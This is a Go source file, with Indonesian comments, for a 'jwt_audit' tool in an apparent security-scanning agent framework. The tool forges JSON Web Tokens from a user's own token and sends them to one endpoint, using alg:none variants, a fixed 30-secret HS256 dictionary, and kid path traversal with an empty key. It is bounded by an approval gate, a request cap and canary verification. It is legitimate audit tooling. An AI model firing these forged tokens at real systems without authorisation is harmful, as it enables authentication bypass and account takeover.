package tools

// jwt_audit — audit token JWT milik user terhadap satu endpoint yang
// mengonsumsinya (T12).
//
// EKSPLOITASI NATIVE, BUKAN MCP (DESIGN/SECURITY.md §8, DESIGN/TOOLS.md §2):
//   - RiskLevel=high → gate manifest M-A: task diparkir pending_confirmation
//     sampai user menyetujui; model tidak bisa mem-bypass.
//   - Token ASLI milik user dipakai sebagai baseline; token palsu dibangun
//     tool dari tes TETAP: alg none/None/NONE (signature kosong), dictionary
//     30 secret lemah (resign HMAC-SHA256 segmen asli), dan kid path
//     (/dev/null, ../../../../../../dev/null) dengan kunci kosong.
//   - Konfirmasi: token palsu T' dianggap diterima hanya bila diperlakukan
//     seperti token asli (status+panjang ≈ S0) DAN berbeda dari token sampah
//     (kontrol Sbad). Baseline dianggap tidak valid (berhenti jujur) bila
//     token asli ditolak (status ≥400) atau responsnya serupa token sampah.
//   - Setiap hit diverifikasi token KEDUA yang independen: claims asli +
//     klaim aditif {"zz_canary":"<rand>"} (tidak ada klaim asli yang diubah).
//   - Token mentah TIDAK PERNAH ditulis ke row/artifact — hanya teknik,
//     label varian, dan entri dictionary yang cocok. Tanpa cracking di luar
//     dictionary tetap; tanpa mengubah klaim selain klaim canary aditif.
//   - Cap request keras.

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

// Batas runtime jwt_audit — keras, bukan saran.
const (
	// jwtAuditMaxReqPerTarget: anggaran request. Batas ATAS satu pass penuh
	// TANPA konfirmasi:
	//
	//	baseline (S0) + kontrol (Sbad)                    = 2
	//	none: 3 varian alg                               = 3
	//	kid: 2 path                                      = 2
	//	weak_secret: dictionary tetap                    = 30
	//	verifikasi (klaim canary aditif; praktik ≤1
	//	karena berhenti pada konfirmasi pertama)         = 2
	//	---------------------------------------------------
	//	total                                             = 39
	//
	// Cap 64 menyisakan ruang kepala. TestJWTAuditCapCoversFullPass menjaga
	// angka ini tetap sinkron dengan korpus.
	jwtAuditMaxReqPerTarget = 64

	// jwtAuditMaxTokenLen: batas panjang token input (byte) — bound parsing.
	jwtAuditMaxTokenLen = 16384
)

// jwtNoneAlgs: varian case alg:none (server berbeda soal case-sensitivity).
var jwtNoneAlgs = []string{"none", "None", "NONE"}

// jwtKidPaths: dua path kid TETAP dengan kunci kosong (/dev/null → "").
var jwtKidPaths = []string{"/dev/null", "../../../../../../dev/null"}

// jwtWeakSecrets: dictionary 30 secret lemah TETAP. Bukan wordlist umum —
// korpus kecil klasik untuk membuktikan "secret bisa ditebak"; tanpa
// cracking di luar daftar ini.
var jwtWeakSecrets = []string{
	"secret", "password", "123456", "12345678", "123456789",
	"qwerty", "abc123", "letmein", "admin", "root",
	"jwt", "jwt-secret", "jwtsecret", "jwt_secret", "JWTSecret",
	"secretkey", "secret_key", "mysecret", "my-secret", "changeme",
	"test", "test123", "demo", "dev", "development",
	"supersecret", "super-secret", "s3cr3t", "key", "private",
}

// jwtToken hasil parse token user. Segment disimpan verbatim supaya claims
// asli tidak pernah di-encode ulang untuk percobaan (kecuali klaim canary
// aditif pada verifikasi).
type jwtToken struct {
	header     map[string]any
	payload    map[string]any
	headerSeg  string
	payloadSeg string
	sigSeg     string
}

// jwtParse memecah token: 3 segmen base64url, header dan payload wajib JSON
// object. Pure function (dipakai FuzzJWTParse) — bounded, tanpa panic.
func jwtParse(raw string) (*jwtToken, error) {
	if raw == "" {
		return nil, errors.New("token kosong")
	}
	if len(raw) > jwtAuditMaxTokenLen {
		return nil, fmt.Errorf("token terlalu panjang (%d > %d byte)", len(raw), jwtAuditMaxTokenLen)
	}
	parts := strings.Split(raw, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("token bukan JWT (butuh 3 segmen, ada %d)", len(parts))
	}
	hb, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return nil, fmt.Errorf("segmen header bukan base64url: %v", err)
	}
	pb, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, fmt.Errorf("segmen payload bukan base64url: %v", err)
	}
	header, err := jwtJSONObject(hb)
	if err != nil {
		return nil, fmt.Errorf("header: %v", err)
	}
	payload, err := jwtJSONObject(pb)
	if err != nil {
		return nil, fmt.Errorf("payload: %v", err)
	}
	return &jwtToken{header: header, payload: payload, headerSeg: parts[0], payloadSeg: parts[1], sigSeg: parts[2]}, nil
}

// jwtJSONObject decode JSON object; json.Number dipakai supaya angka
// (exp/iat) tidak berubah presisi saat di-encode ulang.
func jwtJSONObject(raw []byte) (map[string]any, error) {
	dec := json.NewDecoder(bytes.NewReader(raw))
	dec.UseNumber()
	var m map[string]any
	if err := dec.Decode(&m); err != nil {
		return nil, fmt.Errorf("bukan JSON object: %v", err)
	}
	if m == nil {
		return nil, errors.New("bukan JSON object (null)")
	}
	return m, nil
}

// jwtB64 encode base64url tanpa padding.
func jwtB64(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// jwtEncode marshal header/payload → segmen base64url (map di-marshal
// dengan urutan kunci tetap — deterministik).
func jwtEncode(header, payload map[string]any) (string, string, error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", "", err
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", "", err
	}
	return jwtB64(hb), jwtB64(pb), nil
}

// jwtHMAC: signature HMAC-SHA256 (base64url) atas "<h>.<p>".
func jwtHMAC(headerSeg, payloadSeg string, secret []byte) string {
	mac := hmac.New(sha256.New, secret)
	mac.Write([]byte(headerSeg + "." + payloadSeg))
	return jwtB64(mac.Sum(nil))
}

// jwtCanaryPayload salinan claims asli + klaim aditif zz_canary (tidak ada
// klaim asli yang diubah/dihapus).
func jwtCanaryPayload(payload map[string]any, canary string) map[string]any {
	out := make(map[string]any, len(payload)+1)
	for k, v := range payload {
		out[k] = v
	}
	out["zz_canary"] = canary
	return out
}

// jwtResp ringkas satu respons endpoint (hanya status+panjang yang
// dibandingkan — body tidak pernah disimpan).
type jwtResp struct {
	status int
	length int
}

// jwtPoint: tes yang terkonfirmasi.
type jwtPoint struct {
	technique string
	detail    string // label varian / entri dictionary yang cocok
	evidence  string
}

// jwtAuditResult satu baris artifact jwt_audit.jsonl. Token mentah TIDAK
// PERNAH masuk struct ini.
type jwtAuditResult struct {
	Target    string `json:"target"`
	Technique string `json:"technique,omitempty"`
	Detail    string `json:"detail,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type jwtAuditOutcome struct {
	result   jwtAuditResult
	rows     []registry.Row
	counters map[string]int64
	notes    []string
}

// JWTAudit membuat tool `jwt_audit`.
func JWTAudit() *registry.Tool {
	return &registry.Tool{
		Name:     "jwt_audit",
		Version:  "1.0.0",
		Category: "web",
		Kind:     registry.KindScanner,
		// O-2: high → gateway memarkir task untuk persetujuan user.
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1550.001",
		MitreName:   "Use Alternate Authentication Material: Application Access Token",
		ChainStates: []string{"confirmed"},
		MaxTargets:  1,
		Description: "Audit a user-supplied JWT against one user-approved endpoint: baseline (the original token) vs a garbage-token control, then fixed checks — alg:none acceptance (none/None/NONE, empty signature), a 30-entry weak-secret dictionary (HS256 resign of the original segments), and kid path injection (/dev/null, ../../../../../../dev/null with empty key). A forged token is confirmed only when treated like the original while the control is rejected, and every hit is re-verified with a fresh additive-canary token. The raw token is never written to findings; no cracking beyond the fixed dictionary, no claim modification beyond the additive canary. Requires user approval.",
		Params: []registry.Param{
			{Name: "target", Type: registry.ParamURL, Required: true,
				Description: "Single endpoint URL that consumes the JWT (http(s)://host/path)"},
			{Name: "token", Type: registry.ParamString, Required: true,
				Description: "The user's own JWT (header.payload.signature) — used as the baseline; never stored in findings"},
			{Name: "tests", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: none,weak_secret,kid. Default: all three"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runJWTAudit,
	}
}

func runJWTAudit(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	target := jwtSingleTarget(in.Params, "target")
	if target == "" {
		return registry.Output{}, fmt.Errorf("target kosong")
	}
	if !strings.HasPrefix(target, "http://") && !strings.HasPrefix(target, "https://") {
		return registry.Output{}, fmt.Errorf("target harus http(s)://…")
	}
	rawToken := strings.TrimSpace(strParam(in.Params, "token", ""))
	tok, err := jwtParse(rawToken)
	if err != nil {
		return registry.Output{}, fmt.Errorf("token tidak valid: %v", err)
	}
	want, err := exploitSubset(strParam(in.Params, "tests", ""), []string{"none", "weak_secret", "kid"})
	if err != nil {
		return registry.Output{}, err
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	ev.Progress(0, 1)
	oc := jwtAuditOne(ctx, client, target, tok, want)
	ev.Progress(1, 1)

	counters := oc.counters
	var samples []string
	if oc.result.Technique != "" {
		samples = append(samples, fmt.Sprintf("confirmed jwt weakness @ %s (tes=%s %s)",
			target, oc.result.Technique, oc.result.Detail))
	} else {
		samples = append(samples, "tidak ada kelemahan JWT yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: tes TETAP dibangun tool (alg none/None/NONE; dictionary 30 secret lemah resign HS256 segmen asli; kid /dev/null & traversal dengan kunci kosong) — tanpa cracking di luar dictionary, tanpa mengubah klaim selain klaim canary aditif",
		"konfirmasi: token palsu dianggap diterima hanya bila diperlakukan seperti token asli DAN berbeda dari kontrol token sampah; setiap hit diverifikasi token kedua dengan klaim canary aditif",
		"baseline jujur: bila token asli ditolak (status ≥400) atau responsnya serupa token sampah, audit berhenti (baseline_invalid) tanpa temuan",
		fmt.Sprintf("cap keras %d request", jwtAuditMaxReqPerTarget),
		"token mentah tidak pernah ditulis ke row/artifact — hanya teknik, label varian, dan entri dictionary yang cocok",
	}
	notes = append(notes, oc.notes...)

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "jwt_audit.jsonl")
		if err := writeJSONL(path, []jwtAuditResult{oc.result}); err != nil {
			ev.Log("warn", "gagal menulis jwt_audit.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "jwt_audit.jsonl", 1))
		}
	}
	for k, v := range counters {
		ev.Counter(k, v)
	}
	for _, r := range oc.rows {
		ev.Row(r)
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "jwt_audit", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// jwtAuditOne: baseline → kontrol → tes (none → weak_secret → kid),
// berhenti pada konfirmasi pertama. Deterministik: urutan tes, varian, dan
// dictionary tetap.
func jwtAuditOne(ctx context.Context, c *vulnClient, target string, tok *jwtToken, want map[string]bool) jwtAuditOutcome {
	oc := jwtAuditOutcome{counters: map[string]int64{}}
	oc.result = jwtAuditResult{Target: target}
	used := 0
	finish := func() jwtAuditOutcome {
		oc.result.Requests = used
		oc.result.Note = strings.Join(oc.notes, "; ")
		return oc
	}
	fail := func(msg string) jwtAuditOutcome {
		oc.notes = append(oc.notes, msg)
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}

	// Baseline: token asli (S0) + kontrol token sampah (Sbad).
	s0, err := jwtFetch(ctx, c, target, tok.headerSeg+"."+tok.payloadSeg+"."+tok.sigSeg, &used)
	if err != nil {
		if errors.Is(err, errExploitBudget) {
			return fail("anggaran request habis di baseline")
		}
		return fail("baseline tidak dapat diambil (target mati/timeout?)")
	}
	garbage := exploitCanary() + "." + exploitCanary() + "." + exploitCanary()
	sbad, err := jwtFetch(ctx, c, target, garbage, &used)
	if err != nil {
		if errors.Is(err, errExploitBudget) {
			return fail("anggaran request habis di baseline")
		}
		return fail("kontrol token sampah tidak dapat diambil")
	}

	// Baseline valid: token asli harus DITERIMA (status <400) dan respons
	// kontrol harus BEDA — kalau tidak, differential tidak bermakna dan
	// audit berhenti jujur (anti-FP: endpoint yang menolak semuanya tidak
	// boleh menghasilkan "konfirmasi").
	if s0.status >= 400 {
		oc.counters["baseline_invalid"]++
		oc.notes = append(oc.notes, fmt.Sprintf("token asli ditolak server (HTTP %d) — jwt_audit butuh token valid milik user", s0.status))
		return finish()
	}
	if s0.status == sbad.status && exploitSimilarLen(s0.length, sbad.length) {
		oc.counters["baseline_invalid"]++
		oc.notes = append(oc.notes, "respons token asli dan token sampah serupa — endpoint tidak membedakan token (baseline tidak valid)")
		return finish()
	}

	confirmed := false
	var point jwtPoint
	exhausted := false
	if want["none"] {
		point, confirmed, exhausted = jwtTryNone(ctx, c, target, tok, s0, sbad, &used, &oc)
	}
	if !exhausted && !confirmed && want["weak_secret"] {
		point, confirmed, exhausted = jwtTryWeakSecret(ctx, c, target, tok, s0, sbad, &used, &oc)
	}
	if !exhausted && !confirmed && want["kid"] {
		point, confirmed, exhausted = jwtTryKid(ctx, c, target, tok, s0, sbad, &used, &oc)
	}

	if exhausted {
		oc.notes = append(oc.notes, "anggaran request habis sebelum semua tes selesai — cakupan terbatas")
	}
	if confirmed {
		oc.result.Technique = point.technique
		oc.result.Detail = point.detail
		oc.result.Evidence = point.evidence
		oc.counters["confirmed"]++
		oc.counters["confirmed_"+point.technique]++
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("JWT weakness (%s: %s) — %s", point.technique, point.detail, point.evidence)),
			Extra:  extraJSON(map[string]any{"technique": point.technique, "detail": point.detail, "evidence": point.evidence}),
		})
	}
	return finish()
}

// jwtSingleTarget membaca param URL tunggal: []string dari gateway
// (finalizeURLs mengubah ParamURL menjadi slice), ATAU string dari
// pemanggilan langsung (dev/test). Lebih dari satu entri → ambil yang
// pertama (manifest MaxTargets=1 sudah menolak >1 di gateway).
func jwtSingleTarget(params map[string]any, key string) string {
	switch v := params[key].(type) {
	case []string:
		if len(v) > 0 {
			return strings.TrimSpace(v[0])
		}
	case string:
		return strings.TrimSpace(v)
	}
	return ""
}

// jwtTryNone: header alg none/None/NONE + signature kosong, payload
// verbatim. Hit → verifikasi token kedua (alg sama + klaim canary aditif).
func jwtTryNone(ctx context.Context, c *vulnClient, target string, tok *jwtToken, s0, sbad jwtResp, used *int, oc *jwtAuditOutcome) (jwtPoint, bool, bool) {
	for _, alg := range jwtNoneAlgs {
		hSeg, pSeg, err := jwtEncode(map[string]any{"alg": alg, "typ": "JWT"}, tok.payload)
		if err != nil {
			continue
		}
		token := hSeg + "." + pSeg + "."
		resp, err := jwtFetch(ctx, c, target, token, used)
		if errors.Is(err, errExploitBudget) {
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(resp, s0, sbad) {
			continue
		}
		ev := jwtEvidence("alg="+alg+" + signature kosong diterima", resp, s0, sbad)
		// Verifikasi: token kedua independen (klaim canary aditif).
		pSeg2, err := jwtCanarySeg(tok.payload)
		if err != nil {
			continue
		}
		verify, err := jwtFetch(ctx, c, target, hSeg+"."+pSeg2+".", used)
		if errors.Is(err, errExploitBudget) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "none: verifikasi terpotong anggaran request — hit tidak dilaporkan")
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(verify, s0, sbad) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "none: hit pertama gugur verifikasi klaim canary — tidak dilaporkan")
			continue
		}
		return jwtPoint{technique: "none", detail: "alg=" + alg,
			evidence: ev + "; verifikasi klaim canary aditif diterima"}, true, false
	}
	return jwtPoint{}, false, false
}

// jwtTryWeakSecret: dictionary tetap — resign HMAC-SHA256 segmen ASLI
// (header+payload verbatim). Hit → verifikasi secret sama + klaim canary.
func jwtTryWeakSecret(ctx context.Context, c *vulnClient, target string, tok *jwtToken, s0, sbad jwtResp, used *int, oc *jwtAuditOutcome) (jwtPoint, bool, bool) {
	for _, secret := range jwtWeakSecrets {
		sig := jwtHMAC(tok.headerSeg, tok.payloadSeg, []byte(secret))
		token := tok.headerSeg + "." + tok.payloadSeg + "." + sig
		resp, err := jwtFetch(ctx, c, target, token, used)
		if errors.Is(err, errExploitBudget) {
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(resp, s0, sbad) {
			continue
		}
		ev := jwtEvidence(fmt.Sprintf("secret lemah %q diterima (resign HMAC-SHA256 segmen asli)", secret), resp, s0, sbad)
		// Verifikasi: secret sama + klaim canary aditif (payload di-encode
		// ulang dengan klaim tambahan — klaim asli tidak diubah).
		pSeg2, err := jwtCanarySeg(tok.payload)
		if err != nil {
			continue
		}
		sig2 := jwtHMAC(tok.headerSeg, pSeg2, []byte(secret))
		verify, err := jwtFetch(ctx, c, target, tok.headerSeg+"."+pSeg2+"."+sig2, used)
		if errors.Is(err, errExploitBudget) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "weak_secret: verifikasi terpotong anggaran request — hit tidak dilaporkan")
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(verify, s0, sbad) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "weak_secret: hit pertama gugur verifikasi klaim canary — tidak dilaporkan")
			continue
		}
		return jwtPoint{technique: "weak_secret", detail: "secret=" + secret,
			evidence: ev + "; verifikasi klaim canary aditif dengan secret sama diterima"}, true, false
	}
	return jwtPoint{}, false, false
}

// jwtTryKid: header HS256 + kid path tetap, signature = HMAC dengan kunci
// kosong (/dev/null → ""). Hit → verifikasi path sama + klaim canary.
func jwtTryKid(ctx context.Context, c *vulnClient, target string, tok *jwtToken, s0, sbad jwtResp, used *int, oc *jwtAuditOutcome) (jwtPoint, bool, bool) {
	for _, path := range jwtKidPaths {
		hSeg, _, err := jwtEncode(map[string]any{"alg": "HS256", "kid": path, "typ": "JWT"}, tok.payload)
		if err != nil {
			continue
		}
		sig := jwtHMAC(hSeg, tok.payloadSeg, nil)
		token := hSeg + "." + tok.payloadSeg + "." + sig
		resp, err := jwtFetch(ctx, c, target, token, used)
		if errors.Is(err, errExploitBudget) {
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(resp, s0, sbad) {
			continue
		}
		ev := jwtEvidence("kid="+path+" dengan kunci kosong diterima", resp, s0, sbad)
		pSeg2, err := jwtCanarySeg(tok.payload)
		if err != nil {
			continue
		}
		sig2 := jwtHMAC(hSeg, pSeg2, nil)
		verify, err := jwtFetch(ctx, c, target, hSeg+"."+pSeg2+"."+sig2, used)
		if errors.Is(err, errExploitBudget) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "kid: verifikasi terpotong anggaran request — hit tidak dilaporkan")
			return jwtPoint{}, false, true
		}
		if err != nil || !jwtAccepted(verify, s0, sbad) {
			oc.counters["unverified_hits"]++
			oc.notes = append(oc.notes, "kid: hit pertama gugur verifikasi klaim canary — tidak dilaporkan")
			continue
		}
		return jwtPoint{technique: "kid", detail: "kid=" + path,
			evidence: ev + "; verifikasi klaim canary aditif dengan kid sama diterima"}, true, false
	}
	return jwtPoint{}, false, false
}

// jwtCanarySeg: payload asli + klaim canary aditif → segmen base64url.
func jwtCanarySeg(payload map[string]any) (string, error) {
	pb, err := json.Marshal(jwtCanaryPayload(payload, exploitCanary()))
	if err != nil {
		return "", err
	}
	return jwtB64(pb), nil
}

// jwtAccepted: token palsu diperlakukan seperti token asli DAN berbeda dari
// kontrol token sampah.
func jwtAccepted(resp, s0, sbad jwtResp) bool {
	if resp.status != s0.status || !exploitSimilarLen(resp.length, s0.length) {
		return false
	}
	if resp.status == sbad.status && exploitSimilarLen(resp.length, sbad.length) {
		return false
	}
	return true
}

// jwtEvidence ringkas perbandingan status/panjang (tanpa body/token).
func jwtEvidence(what string, resp, s0, sbad jwtResp) string {
	return fmt.Sprintf("%s: HTTP %d (%dB) = seperti token asli HTTP %d (%dB); token sampah HTTP %d (%dB)",
		what, resp.status, resp.length, s0.status, s0.length, sbad.status, sbad.length)
}

// jwtFetch satu GET dengan Authorization: Bearer <token>, dihitung
// anggaran. errExploitBudget bila anggaran habis.
func jwtFetch(ctx context.Context, c *vulnClient, target, token string, used *int) (jwtResp, error) {
	if *used >= jwtAuditMaxReqPerTarget {
		return jwtResp{}, errExploitBudget
	}
	*used++
	status, _, body, err := c.doReq(ctx, target, http.MethodGet,
		map[string]string{"Authorization": "Bearer " + token}, "")
	if err != nil {
		return jwtResp{}, err
	}
	return jwtResp{status: status, length: len(body)}, nil
}
